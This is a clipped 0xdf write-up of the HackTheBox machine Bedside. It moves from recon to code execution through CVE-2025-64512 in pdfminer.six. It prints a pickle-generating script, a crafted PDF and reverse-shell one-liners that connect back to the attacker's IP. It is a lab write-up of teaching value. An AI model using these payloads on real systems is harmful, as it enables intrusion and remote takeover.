---
title: "HTB: Bedside"
source: https://0xdf.gitlab.io/2026/12/05/htb-bedside.html
source_host: 0xdf.gitlab.io
clip_date: 2026-12-06T09:01:37+08:00
trace_id: a8312b2f-afc6-4b74-9b77-2303bbb294a1
content_hash: 2b3ea429520ab9b61de082b1d224db814d23e674ffebcaa2f1d939e462f49bf3
status: synced
tags:
  - 漏洞分析
  - Linux安全
series: null
feed_source: 0xdf·HTB/逆向
ai_summary: TL;DR：利用 pdfminer.six 反序列化漏洞进入共享主机网络的容器，再借 esm.sh 路径穿越与 MONAI 检查点反序列化提权至 root。
ai_summary_style: key-points
images_status:
  total: 20
  succeeded: 17
  failed_urls:
    - https://www.hackthebox.com/badge/image/109523
    - https://www.hackthebox.com/badge/image/109523
    - https://www.hackthebox.com/badge/image/1034350
notion_page_id: 42e75244-d011-81bc-bdeb-fe5194c9e354
ioc:
  cves:
    - CVE-2025-58756
    - CVE-2025-59341
    - CVE-2025-64512
    - CVE-2026-102657
    - CVE-2026-44593
    - CVE-2026-44594
  cwes: []
  hashes:
    - bdae73e4cd1c4077b93b25e7584edcc5
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> TL;DR：利用 pdfminer.six 反序列化漏洞进入共享主机网络的容器，再借 esm.sh 路径穿越与 MONAI 检查点反序列化提权至 root。
> 
> - **入口与暴露面：** 目标开放 22/80，3000 被过滤；80 端口按 Host 头路由到 `bedside.htb` 与 `research.bedside.htb`，后者提供图片/PDF 上传，响应头泄露 `X-Powered-By: pdfminer.six`。
> - **初始 RCE：** 上传站点用 pdfminer.six 20250506 处理 PDF，存在 CVE-2025-64512；构造 PDF 将字体 `/Encoding` 指向可写目录下的 `malicious`，使 `CMapDB._load_data()` 加载 `malicious.pickle.gz` 并 `pickle.loads()` 执行命令。
> - **容器与横向：** 获得 `datawrangler` shell；容器以 `--network host` 运行，可访问宿主机 localhost:3000 的 esm.sh 开发服务；利用其目录穿越读取宿主机 SSH 私钥，登录为 `developer`。
> - **提权路径：** `developer` 可 sudo 运行 `/opt/trainer/bedside_trainer.py`；脚本用 MONAI `CheckpointLoader`/`torch.load` 加载 `/datastore/checkpoints` 中最新的 `.pt`，而该目录对容器内 `datawrangler` 可写。
> - **利用细节：** 植入恶意 PyTorch checkpoint 触发 pickle 反序列化，执行 `cp /bin/bash /var/tmp/0xdf; chmod 6777`；因 `/tmp` 与 `/dev/shm` 为 nosuid，选择 `/var/tmp` 获得 root shell。

[HTB: Bedside](https://0xdf.gitlab.io/2026/12/05/htb-bedside.html)

![](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/bedside-cover.webp)

Bedside is a medical clinic bringing AI into healthcare, with a research portal that accepts image and PDF uploads. The uploaded PDFs are processed by pdfminer.six, and I’ll exploit a deserialization vulnerability in how it loads font mappings to get execution in a container. That container shares the host’s network, which gives me access to an esm.sh development server that’s blocked from the outside. I’ll abuse a directory traversal in it to read an SSH key from the host. For root, I’ll abuse a sudo rule on a MONAI model training script, using the container’s write access to a shared directory to plant a malicious PyTorch checkpoint that’s deserialized when the script runs.

## Box Info

[![Bedside](https://0xdf.gitlab.io/icons/box-bedside.webp)](https://hackthebox.com/machines/bedside)

[Bedside](https://hackthebox.com/machines/bedside)

Medium

Retire Date 05 Dec 2026

![Linux](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/85d7b9cda22fbe98.png)

OS ![Linux](https://0xdf.gitlab.io/icons/Linux.webp)

Rated Difficulty ![Rated difficulty for Bedside](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/bedside-diff.webp)

![Rated difficulty for Bedside](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a9ee9cc608824558.png)

Radar Graph ![Radar chart for Bedside](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/bedside-radar.webp)

![Radar chart for Bedside](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/5fa4bd473ef0f5f9.png)

User

00:07:57 [s30s0ft](https://app.hackthebox.com/users/109523)

![⚠️ 图片托管失败 · s30s0ft](https://www.hackthebox.com/badge/image/109523)

Root

00:10:32 [s30s0ft](https://app.hackthebox.com/users/109523)

Creator [holdthefort](https://app.hackthebox.com/users/1034350)

![⚠️ 图片托管失败 · holdthefort](https://www.hackthebox.com/badge/image/1034350)

## Recon

### Initial Scanning

`nmap` finds two open TCP ports, SSH (22) and HTTP (80):

```swift
oxdf@hacky$ sudo nmap -p- --reason --min-rate 10000 10.129.248.191
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-29 00:32 UTC
Nmap scan report for 10.129.248.191
Host is up, received echo-reply ttl 63 (0.028s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE    SERVICE REASON
22/tcp   open     ssh     syn-ack ttl 63
80/tcp   open     http    syn-ack ttl 63
3000/tcp filtered ppp     no-response

Nmap done: 1 IP address (1 host up) scanned in 6.64 seconds
oxdf@hacky$ sudo nmap -p 22,80 -sCV 10.129.248.191
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-29 00:33 UTC
Nmap scan report for 10.129.248.191
Host is up (0.020s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68
|_http-title: Did not follow redirect to http://bedside.htb/
|_http-server-header: Apache/2.4.68 (Debian)
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.19 seconds
```

Port 3000 is also reporting as filtered. This could be a handful of things, but I’ll want to check that out later.

Based on the [OpenSSH version](https://0xdf.gitlab.io/cheatsheets/os#debian), the host is likely running Debian 13 Trixie.

Both of the ports show a TTL of 63, which matches the [expected TTL](https://0xdf.gitlab.io/cheatsheets/os#os-identification) for Linux one hop away.

There’s a redirect to `bedside.htb` on port 80.

### Subdomain Brute Force - TCP 80

I’ll explore the virtual host-based routing (redirect based on hostname) on port 80. I’ll use `curl` with HEAD requests to see how the server handles these redirects:

```
oxdf@hacky$ curl -I http://10.129.248.191
HTTP/1.1 301 Moved Permanently
Date: Sun, 29 Nov 2026 00:44:16 GMT
Server: Apache/2.4.68 (Debian)
Location: http://bedside.htb/
Content-Type: text/html; charset=iso-8859-1

oxdf@hacky$ curl -I http://10.129.248.191/testpath
HTTP/1.1 301 Moved Permanently
Date: Sun, 29 Nov 2026 00:44:22 GMT
Server: Apache/2.4.68 (Debian)
Location: http://bedside.htb/testpath
Content-Type: text/html; charset=iso-8859-1

oxdf@hacky$ curl -I http://10.129.248.191/testpath -H "Host: 0xdf.bedside.htb"
HTTP/1.1 301 Moved Permanently
Date: Sun, 29 Nov 2026 00:44:32 GMT
Server: Apache/2.4.68 (Debian)
Location: http://bedside.htb/testpath
Content-Type: text/html; charset=iso-8859-1
```

It seems to preserve the path and redirect to the base domain for any domains that don’t match it.

I’ll use `ffuf` to look for any subdomains of `bedside.htb` that don’t respond with this redirect, using `-ac` to [auto-calibrate](https://www.youtube.com/watch?v=scHcQIDHcsc) against that default response:

```
oxdf@hacky$ ffuf -u http://10.129.248.191 -H "Host: FUZZ.bedside.htb" -w /opt/SecLists/Discovery/DNS/subdomains-top1million-20000.txt -ac

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.248.191
 :: Wordlist         : FUZZ: /opt/SecLists/Discovery/DNS/subdomains-top1million-20000.txt
 :: Header           : Host: FUZZ.bedside.htb
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

research                [Status: 200, Size: 3152, Words: 313, Lines: 80, Duration: 26ms]
:: Progress: [19966/19966] :: Job [1/1] :: 1980 req/sec :: Duration: [0:00:14] :: Errors: 0 ::
```

It finds one, `research`. I’ll add it and the base domain to my `/etc/hosts` file:

```
10.129.248.191 bedside.htb research.bedside.htb
```

I’ll re-scan each site with `nmap` by hostname to make sure I didn’t miss anything, but there’s nothing new beyond what my normal enumeration will reveal.

### bedside.htb - TCP 80

#### Site

The site is for a medical clinic:

 ![Bedside Clinic homepage about heart health and AI, with About Us, Treatments, AI Innovations, and Contact sections, and the contact@bedside.htb email at the bottom](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-bf38e218e0f8.webp)![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

There’s an email address at the bottom of the page, `contact@bedside.htb`. Otherwise, the page is all about bringing AI into healthcare, but there’s not much else here.

#### Tech Stack

The HTTP response headers show just Apache:

```yaml
HTTP/1.1 200 OK
Date: Sun, 29 Nov 2026 00:47:19 GMT
Server: Apache/2.4.68 (Debian)
Vary: Accept-Encoding
Content-Length: 7189
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8
```

Despite the fact that there doesn’t appear to be anything dynamic on the site, the main page loads as `/index.php`, suggesting a PHP site.

The 404 page matches the default [PHP-FPM](https://0xdf.gitlab.io/cheatsheets/404#php-fpm) 404:

![Default PHP-FPM 404 page reading File not found.](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-52a296839e38.webp)

#### Directory Brute Force

I’ll run `feroxbuster` against the site, and include `-x php` since the site runs on PHP:

```sql
oxdf@hacky$ feroxbuster -u http://bedside.htb -x php

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.11.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://bedside.htb
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.11.0
 🔎  Extract Links         │ true
 💲  Extensions            │ [php]
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        9l       32w      313c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       29w      316c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        1l        3w       16c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET      165l      726w     7189c http://bedside.htb/
301      GET        9l       29w      355c http://bedside.htb/javascript => http://bedside.htb/javascript/
200      GET      165l      726w     7189c http://bedside.htb/index.php
301      GET        9l       29w      362c http://bedside.htb/javascript/jquery => http://bedside.htb/javascript/jquery/
200      GET    10907l    44549w   289782c http://bedside.htb/javascript/jquery/jquery
[####################] - 86s    90012/90012   0s      found:5       errors:0
[####################] - 82s    30000/30000   365/s   http://bedside.htb/ 
[####################] - 85s    30000/30000   354/s   http://bedside.htb/javascript/ 
[####################] - 79s    30000/30000   379/s   http://bedside.htb/javascript/jquery/
```

It finds `/index.php`, but nothing else.

### research.bedside.htb - TCP 80

#### Site

This is the Bedside Research Portal:

![Bedside Research Portal with a notice listing accepted formats of jpeg, jpg, png, bmp, tiff, dcm, and pdf, and an Upload Research Files form](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/054aac81854133ed.png)

![Bedside Research Portal with a notice listing accepted formats of jpeg, jpg, png, bmp, tiff, dcm, and pdf, and an Upload Research Files form](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-054aac818541.webp)

There’s an upload function that allows for limited image and PDF formats. If I give it an image, it uploads:

![Upload form message reading File uploaded successfully 0xdf.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/7065214a40666a9e.png)

![Upload form message reading File uploaded successfully 0xdf.png](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-7065214a4066.webp)

There’s no indication about where the image is stored or if it is accessible from the webserver. If I try to change the file extension, it reports failure:

![Upload form error reading Invalid file type, with allowed types jpeg, jpg, png, bmp, tiff, dcm, pdf, gz, and zip](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/49556127bea30cc8.png)

![Upload form error reading Invalid file type, with allowed types jpeg, jpg, png, bmp, tiff, dcm, pdf, gz, and zip](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-49556127bea3.webp)

The error lists two extensions that the notice on the page doesn’t, `gz` and `zip`.

If I try a non-image file with an image extension, it returns a different error:

![Burp Repeater uploading a PHP webshell as 0xdf.png with an image/png content type, and the response showing MIME type mismatch, unable to upload file to destination /var/www/research.bedside.htb/uploads](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/49266e60ce213e1e.png)

![Burp Repeater uploading a PHP webshell as 0xdf.png with an image/png content type, and the response showing MIME type mismatch, unable to upload file to destination /var/www/research.bedside.htb/uploads](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-49266e60ce21.webp)

This leaks the full path of the `uploads` directory. I can guess that this maps to `/uploads`. Visiting it returns 403. I can access my uploaded file with its same name:

![Browser showing the uploaded image at research.bedside.htb/uploads/0xdf.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/3c62447603f14b46.png)

![Browser showing the uploaded image at research.bedside.htb/uploads/0xdf.png](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-3c62447603f1.webp)

With the site checking both the extension and the content of the file, uploading a PHP webshell is a dead end.

#### Tech Stack

The HTTP response headers show Apache, but also an `X-Powered-By` header of `pdfminer.six`:

```yaml
HTTP/1.1 200 OK
Date: Sun, 29 Nov 2026 00:52:55 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: pdfminer.six
Vary: Accept-Encoding
Content-Length: 3152
Keep-Alive: timeout=5, max=98
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8
```

That fits with the note under the upload form that certain file formats may be converted to standardized formats. It seems uploaded PDFs are processed on the server with pdfminer.six.

The main page also loads here as `/index.php`, and the 404 page is the same default [PHP-FPM](https://0xdf.gitlab.io/cheatsheets/404#php-fpm) 404.

#### Directory Brute Force

I’ll run `feroxbuster` against the site, and include `-x php`:

```sql
oxdf@hacky$ feroxbuster -u http://research.bedside.htb -x php

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.11.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://research.bedside.htb
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.11.0
 🔎  Extract Links         │ true
 💲  Extensions            │ [php]
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        9l       32w      322c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       29w      325c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        1l        3w       16c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        9l       29w      370c http://research.bedside.htb/uploads => http://research.bedside.htb/uploads/
301      GET        9l       29w      373c http://research.bedside.htb/javascript => http://research.bedside.htb/javascript/
200      GET       79l      331w     3152c http://research.bedside.htb/index.php
200      GET       79l      331w     3152c http://research.bedside.htb/
301      GET        9l       29w      380c http://research.bedside.htb/javascript/jquery => http://research.bedside.htb/javascript/jquery/
200      GET    10907l    44549w   289782c http://research.bedside.htb/javascript/jquery/jquery
[####################] - 2m    120016/120016  0s      found:6       errors:30
[####################] - 2m     30000/30000   297/s   http://research.bedside.htb/ 
[####################] - 2m     30000/30000   305/s   http://research.bedside.htb/uploads/ 
[####################] - 2m     30000/30000   287/s   http://research.bedside.htb/javascript/ 
[####################] - 2m     30000/30000   318/s   http://research.bedside.htb/javascript/jquery/
```

This is another way to find the `uploads` directory.

## Shell as datawrangler in container

### CVE-2025-64512 Background

[pdfminer.six](https://github.com/pdfminer/pdfminer.six) describes itself as:

> Pdfminer.six is a community maintained fork of the original PDFMiner. It is a tool for extracting information from PDF documents. It focuses on getting and analyzing text data. Pdfminer.six extracts the text from a page directly from the sourcecode of the PDF. It can also be used to get the exact location, font or color of the text.
> 
> It is built in a modular way such that each component of pdfminer.six can be replaced easily. You can implement your own interpreter or rendering device that uses the power of pdfminer.six for other purposes than text analysis.

Searching for vulnerabilities in it, I’ll find many references to CVE-2025-64512:

![Search results for pdfminer.six vulnerabilities, with several results about CVE-2025-64512, insecure pickle deserialization leading to arbitrary code execution through a crafted PDF](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/660eea4c2461833d.png)

![Search results for pdfminer.six vulnerabilities, with several results about CVE-2025-64512, insecure pickle deserialization leading to arbitrary code execution through a crafted PDF](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-bedside-660eea4c2461.webp)

NIST describes [CVE-2025-64512](https://nvd.nist.gov/vuln/detail/cve-2025-64512) as:

> Pdfminer.six is a community maintained fork of the original PDFMiner, a tool for extracting information from PDF documents. Prior to version 20251107, pdfminer.six will execute arbitrary code from a malicious pickle file if provided with a malicious PDF file. The `CMapDB._load_data()` function in pdfminer.six uses `pickle.loads()` to deserialize pickle files. These pickle files are supposed to be part of the pdfminer.six distribution stored in the `cmap/` directory, but a malicious PDF can specify an alternative directory and filename as long as the filename ends in `.pickle.gz`. A malicious, zipped pickle file can then contain code which will automatically execute when the PDF is processed. Version 20251107 fixes the issue.

A malicious PDF can reference a `.pickle.gz` file in a way that will lead to that file being passed to `pickle.loads()`, which is a very dangerous function in Python, and can lead to remote code execution.

[This advisory](https://github.com/pdfminer/pdfminer.six/security/advisories/GHSA-wf5f-4jwr-ppcp) has details on the vulnerability, as well as steps to exploit it.

### RCE Shell

#### Generate Pickle Payload

I’ll use the Python code in the advisory to generate a payload:

```python
#!/usr/bin/env python3
import pickle
import gzip


class EvilPayload:
    def __reduce__(self):
        code = 'import os,pty,socket;s=socket.socket();s.connect(("10.10.15.169",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("sh")'
        return (exec, (code,))

print("Creating demonstration pickle file...")
demo_cmap_data = EvilPayload()

with gzip.open("./malicious.pickle.gz", 'wb') as f:
    pickle.dump(demo_cmap_data, f)
print(f"Created demonstration pickle file: {target_path}")
```

I’ll make two changes from the code in the advisory to get the code above:

-   `code` will be a simple Python reverse shell (Python3 shortest) from [revshells.com](https://www.revshells.com/).
-   I’ll return `(exec, (code,))` rather than `(eval, (code,))`, as that gives access to more functionality, like importing libraries.

I’ll run this to generate the serialized pickle payload:

```
oxdf@hacky$ uv run payload.py 
Creating demonstration pickle file...
Created demonstration pickle file: ./malicious.pickle.gz
```

#### Generate PDF

I’ll take the sample PDF from the bottom of the advisory and paste it into a text editor as `malicious.pdf`:

```css
%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj

2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj

3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj

4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(Malicious PDF) Tj
ET
endstream
endobj

5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /MaliciousFont-Identity-H
/Encoding /#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fmalicious
/DescendantFonts [6 0 R]
>>
endobj

6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /MaliciousFont
/CIDSystemInfo
<<
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj

7 0 obj
<<
/Type /FontDescriptor
/FontName /MaliciousFont
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj

xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

The important part is the `/Encoding` entry of the font in object 5. pdfminer.six takes that value as the name of a CMap (a character mapping for the font), and loads it from a file with that name plus `.pickle.gz`. By default, the exploit POC references a payload at `/pdfs/malicious`. I’ll update this to `/#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fmalicious`, a directory I can write to. The `/` are encoded as `#2F` in this format.

#### Upload

I’ll start `nc` listening on TCP 443, and upload first the pickle file, so that it’s in place when the PDF is processed. Next I’ll upload the PDF, and within half a minute I’ll get a connection:

```
oxdf@hacky$ nc -lnvp 443
Listening on 0.0.0.0 443
Connection received on 10.129.248.191 47050
$ 
```

#### Stable Shell

Unfortunately, the shell dies pretty quickly. A solution for this is rather than having Python start the shell (and then it dies when Python ends), have it start a [bash reverse shell](https://www.youtube.com/watch?v=OjkVep2EIlw). I’ll update my `payload.py`:

```python
code = '''import os; os.system("bash -c 'bash -i >& /dev/tcp/10.10.15.169/443 0>&1'")'''
```

And recreate and reupload. This shell is more stable:

```
oxdf@hacky$ nc -lnvp 443
Listening on 0.0.0.0 443
Connection received on 10.129.248.191 59532
datawrangler@data-wrangler:/app$
```

## Shell as developer

### Enumeration

#### Container

This shell is in a Docker container. There’s a `.dockerenv` file at the system root:

```yaml
datawrangler@data-wrangler:/$ ls -la
total 72
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 .
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 ..
-rwxr-xr-x   1 root         root       0 Nov 11  2025 .dockerenv
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 app
lrwxrwxrwx   1 root         root       7 Aug 24  2025 bin -> usr/bin
drwxr-xr-x   2 root         root    4096 Aug 24  2025 boot
drwxrwx---   8 datawrangler dataops 4096 Jul 13 13:00 datastore
drwxr-xr-x   5 root         root     360 Nov 29 00:21 dev
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 etc
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 home
lrwxrwxrwx   1 root         root       7 Aug 24  2025 lib -> usr/lib
lrwxrwxrwx   1 root         root       9 Aug 24  2025 lib64 -> usr/lib64
drwxr-xr-x   2 root         root    4096 Nov  3  2025 media
drwxr-xr-x   2 root         root    4096 Nov  3  2025 mnt
drwxr-xr-x   2 root         root    4096 Nov  3  2025 opt
dr-xr-xr-x 305 root         root       0 Nov 29 00:21 proc
drwx------   1 root         root    4096 Nov  4  2025 root
drwxr-xr-x   3 root         root    4096 Nov  3  2025 run
lrwxrwxrwx   1 root         root       8 Aug 24  2025 sbin -> usr/sbin
drwxr-xr-x   2 root         root    4096 Nov  3  2025 srv
dr-xr-xr-x  13 root         root       0 Nov 29 00:20 sys
drwxrwxrwt   1 root         root    4096 Jul 13 13:00 tmp
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 usr
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 var
```

It’s also missing common binaries such as `ping`, `wget`, `netstat`, `ss`, `ifconfig`, and `ip`.

`fib_trie` does show it has multiple IPs, including the 10.129 one I was given as the target and 172.17.0.1:

```sql
datawrangler@data-wrangler:/$ cat /proc/net/fib_trie
Main:
  +-- 0.0.0.0/0 3 0 5
     +-- 0.0.0.0/4 2 0 2
        |-- 0.0.0.0
           /0 universe UNICAST
        +-- 10.129.0.0/16 2 0 2
           |-- 10.129.0.0
              /16 link UNICAST
           +-- 10.129.248.0/21 2 0 2
              |-- 10.129.248.191
                 /32 host LOCAL
              |-- 10.129.255.255
                 /32 link BROADCAST
     +-- 127.0.0.0/8 2 0 2
        +-- 127.0.0.0/31 1 0 0
           |-- 127.0.0.0
              /8 host LOCAL
           |-- 127.0.0.1
              /32 host LOCAL
        |-- 127.255.255.255
           /32 link BROADCAST
     +-- 172.17.0.0/16 2 0 2
        +-- 172.17.0.0/31 1 0 0
           |-- 172.17.0.0
              /16 link UNICAST
           |-- 172.17.0.1
              /32 host LOCAL
        |-- 172.17.255.255
           /32 link BROADCAST
Local:
  +-- 0.0.0.0/0 3 0 5
     +-- 0.0.0.0/4 2 0 2
        |-- 0.0.0.0
           /0 universe UNICAST
        +-- 10.129.0.0/16 2 0 2
           |-- 10.129.0.0
              /16 link UNICAST
           +-- 10.129.248.0/21 2 0 2
              |-- 10.129.248.191
                 /32 host LOCAL
              |-- 10.129.255.255
                 /32 link BROADCAST
     +-- 127.0.0.0/8 2 0 2
        +-- 127.0.0.0/31 1 0 0
           |-- 127.0.0.0
              /8 host LOCAL
           |-- 127.0.0.1
              /32 host LOCAL
        |-- 127.255.255.255
           /32 link BROADCAST
     +-- 172.17.0.0/16 2 0 2
        +-- 172.17.0.0/31 1 0 0
           |-- 172.17.0.0
              /16 link UNICAST
           |-- 172.17.0.1
              /32 host LOCAL
        |-- 172.17.255.255
           /32 link BROADCAST
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

A container on Docker’s default bridge network would have a single address like 172.17.0.2. This one holds the target’s 10.129 address and 172.17.0.1, which is the host’s side of the Docker bridge. This suggests the container is being run with `docker run --network host`, which shares the host’s network stack with the container. That means `localhost` in this container is the host’s `localhost`, and services listening on the host are reachable from here.

`/etc/os-release` shows this is Debian 13 matching what I identified with `nmap`:

```bash
PRETTY_NAME="Debian GNU/Linux 13 (trixie)"
NAME="Debian GNU/Linux"
VERSION_ID="13"
VERSION="13 (trixie)"
VERSION_CODENAME=trixie
DEBIAN_VERSION_FULL=13.1
ID=debian
HOME_URL="https://www.debian.org/"
SUPPORT_URL="https://www.debian.org/support"
BUG_REPORT_URL="https://bugs.debian.org/"
```

#### Users

The datawrangler user’s home directory is very empty:

```haskell
datawrangler@data-wrangler:~$ ls -la
total 24
drwx------ 1 datawrangler dataops 4096 Nov 30 12:11 .
drwxr-xr-x 1 root         root    4096 Jul 13 13:00 ..
lrwxrwxrwx 1 datawrangler dataops    9 Jun  5 10:29 .bash_history -> /dev/null
-rw-r--r-- 1 datawrangler dataops  220 Jul 30  2025 .bash_logout
-rw-r--r-- 1 datawrangler dataops 3526 Jul 30  2025 .bashrc
-rw-r--r-- 1 datawrangler dataops  807 Jul 30  2025 .profile
```

datawrangler is the only user with a home directory in `/home`:

```
datawrangler@data-wrangler:/home$ ls
datawrangler
```

datawrangler and root are the only users with shells configured in `passwd`:

```bash
datawrangler@data-wrangler:/$ cat /etc/passwd | grep 'sh$'
root:x:0:0:root:/root:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
```

#### pdf_watcher.py

My shell on this container lands in `/app`, where there are two files:

```
datawrangler@data-wrangler:/app$ ls
pdf_watcher.py  requirements.txt
```

`requirements.txt` shows a single package:

```
pdfminer.six==20250506
```

This is pinned to the vulnerable version of `pdfminer.six`. `pdf_watcher.py` is of the following structure:

```python
import subprocess
import glob
import os
import time
import sys
import uuid
import stat
from pathlib import Path

# Container paths
#UPLOAD_DIR = "/var/www/html/uploads"
UPLOAD_DIR = "/var/www/research.bedside.htb/uploads"
OUTPUT_DIR = "/datastore/staging"

TIMEOUT = 10
SLEEP_INTERVAL = 30

os.makedirs(OUTPUT_DIR, exist_ok=True)

def is_suspicious_filename(name: str) -> bool:
    ...[snip]...

def process_pdf(pdf_path, randomized_name):
    ...[snip]...

def main():
    while True:
        pdf_files = glob.glob(os.path.join(UPLOAD_DIR, "*.pdf"))
        if not pdf_files:
            print("No PDF files found.")
            time.sleep(SLEEP_INTERVAL)
            continue

        for pdf_path in pdf_files:
            randomized_name = str(uuid.uuid4())
            process_pdf(pdf_path, randomized_name)

        time.sleep(SLEEP_INTERVAL)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("Shutting down...")
        sys.exit(0)
```

It is checking for PDFs in the upload directory and processing them into the output directory using `pdf2txt.py` from `pdfminer.six`:

```python
    output_file = os.path.join(OUTPUT_DIR, f"{randomized_name}.txt")

    try:
        subprocess.run(
            ["pdf2txt.py", pdf_path, "-o", output_file],
            timeout=TIMEOUT,
            check=True
        )
```

This shows how the exploit worked and why it lands in this container. The 30 second `SLEEP_INTERVAL` is why it took up to half a minute for my shell to connect back. The 10 second `TIMEOUT` is why the first shell died so quickly. That shell lived inside the `pdf2txt.py` process, which gets killed at the timeout, while the `bash` shell is a separate process that survives it.

